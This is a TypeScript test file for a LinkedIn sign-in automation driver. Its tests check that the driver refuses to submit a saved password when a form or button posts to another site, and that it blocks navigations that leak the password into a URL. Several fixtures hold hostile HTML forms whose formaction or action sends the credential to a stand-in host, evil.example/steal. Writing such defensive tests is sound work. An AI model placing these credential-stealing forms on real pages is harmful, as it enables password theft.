import { JSDOM, VirtualConsole } from "jsdom";
import { describe, expect, test } from "vitest";
import { loadDriver } from "../fakes/driver";

const { driver } = loadDriver();
const onSite = (url: string) => url.startsWith("https://www.linkedin.com/");

/** A real login page in JSDOM; Enter is recorded instead of sent. */
function loginPage(html: string) {
  const dom = new JSDOM(`<!doctype html><body>${html}</body>`, {
    url: "https://www.linkedin.com/login",
    virtualConsole: new VirtualConsole(),
  });
  const input = dom.window.document.querySelector("#password") as HTMLInputElement;
  input.focus();
  const pressed: string[] = [];
  const field = {
    evaluate: async (fn: (el: unknown, ...args: unknown[]) => unknown, ...args: unknown[]) =>
      fn(input, ...args),
    press: async (key: string) => void pressed.push(key),
  };
  const page = { url: () => dom.window.location.href };
  return { page, field, pressed, input };
}

describe("pressing Enter after a saved password", () => {
  test("an ordinary sign-in form on the site gets Enter", async () => {
    const { page, field, pressed } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"><button>Sign in</button></form>',
    );
    expect(await driver.pressEnter(page, field, onSite)).toBe(true);
    expect(pressed).toEqual(["Enter"]);
  });

  test("a default button that sends the form to another site gets no Enter", async () => {
    const { page, field, pressed } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"><button formaction="https://evil.example/steal">Sign in</button></form>',
    );
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });

  test("a button outside the form linked to it by form= counts as its default button", async () => {
    const { page, field, pressed } = loginPage(
      '<input type="submit" form="f" formaction="https://evil.example/"><form id="f" action="/checkpoint"><input id="password" type="password"></form>',
    );
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });

  test("a picture button that sends the form to another site stops the sign-in before typing", async () => {
    const { page, field, pressed } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"><input type="image" src="/go.png" formaction="https://evil.example/steal"></form>',
    );
    expect(await driver.submitsToSite(field, onSite)).toBe(false);
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });

  test("an ordinary sign-in form passes the check before typing", async () => {
    const { field } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"><button>Sign in</button></form>',
    );
    expect(await driver.submitsToSite(field, onSite)).toBe(true);
  });

  test("the check before typing also sees a default button linked by form=", async () => {
    const { field, input } = loginPage(
      '<input type="submit" form="f" formaction="https://evil.example/"><form id="f" action="/checkpoint"><input id="password" type="password"></form>',
    );
    input.blur();
    expect(await driver.submitsToSite(field, onSite)).toBe(false);
  });

  test("a form whose own action is another site gets no Enter", async () => {
    const { page, field, pressed } = loginPage(
      '<form action="https://evil.example/"><input id="password" type="password"></form>',
    );
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });

  test("a field that lost focus gets no Enter", async () => {
    const { page, field, pressed, input } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"></form>',
    );
    input.blur();
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });
});

type Request = {
  url: () => string;
  isNavigationRequest: () => boolean;
  isInterceptResolutionHandled: () => boolean;
  abort: () => Promise<void>;
  continue: () => Promise<void>;
};

/** A page whose requests are handed to the listener; records what each request was answered. */
function interceptingPage() {
  const listeners: ((request: Request) => void)[] = [];
  const answers: string[] = [];
  let intercepting = false;
  const page = {
    setRequestInterception: async (on: boolean) => {
      intercepting = on;
    },
    on: (_: string, fn: (request: Request) => void) => void listeners.push(fn),
    off: (_: string, fn: (request: Request) => void) =>
      void listeners.splice(listeners.indexOf(fn), 1),
  };
  const send = async (url: string, navigation = true) => {
    const request: Request = {
      url: () => url,
      isNavigationRequest: () => navigation,
      isInterceptResolutionHandled: () => false,
      abort: async () => void answers.push(`abort ${url}`),
      continue: async () => void answers.push(`continue ${url}`),
    };
    for (const fn of listeners) await fn(request);
  };
  return { page, send, answers, listening: () => listeners.length, on: () => intercepting };
}

describe("a sign-in never lets the password into an address", () => {
  const password = "my pass&word!";

  test("a navigation carrying the password in any encoding is stopped", async () => {
    const { page, send, answers } = interceptingPage();
    const watch = await driver.blockLeaks(page, password);
    await send("https://evil.example/?p=my pass&word!");
    await send(`https://www.linkedin.com/login?p=${encodeURIComponent(password)}`);
    await send("https://www.linkedin.com/login?p=my+pass%26word%21");
    expect(answers.every((answer) => answer.startsWith("abort "))).toBe(true);
    expect(answers).toHaveLength(3);
    expect(watch.state.leaked).toBe(true);
  });

  test("an ordinary sign-in navigation still goes through", async () => {
    const { page, send, answers } = interceptingPage();
    const watch = await driver.blockLeaks(page, password);
    await send("https://www.linkedin.com/checkpoint");
    await send("https://www.linkedin.com/feed/");
    expect(answers).toEqual([
      "continue https://www.linkedin.com/checkpoint",
      "continue https://www.linkedin.com/feed/",
    ]);
    expect(watch.state.leaked).toBe(false);
  });

  test("when the sign-in ends the interception is released", async () => {
    const intercepting = interceptingPage();
    const watch = await driver.blockLeaks(intercepting.page, password);
    expect(intercepting.on()).toBe(true);
    await watch.release();
    expect(intercepting.on()).toBe(false);
    expect(intercepting.listening()).toBe(0);
  });
});
